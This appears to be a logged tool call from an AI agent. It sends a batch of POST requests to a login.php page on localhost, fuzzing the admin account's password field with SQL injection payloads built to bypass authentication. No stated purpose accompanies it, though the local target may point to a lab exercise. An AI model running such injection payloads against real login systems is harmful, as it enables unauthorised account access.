# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":4,"form":{"password":"{{params(pw)}}","username":"{{params(u)}}"},"fuzztag":true,"max-requests":8,"method":"POST","url":"http://127.0.0.1:8080/login.php","variables":{"pw":["'/**/OR/**/1=1#","x","anything","x'/**/OR/**/1=1#","'/**/OR/**/'1'='1"],"u":["admin","admin","admin","admin","admin"]}},"identifier":"login_bypass_batch"}
```

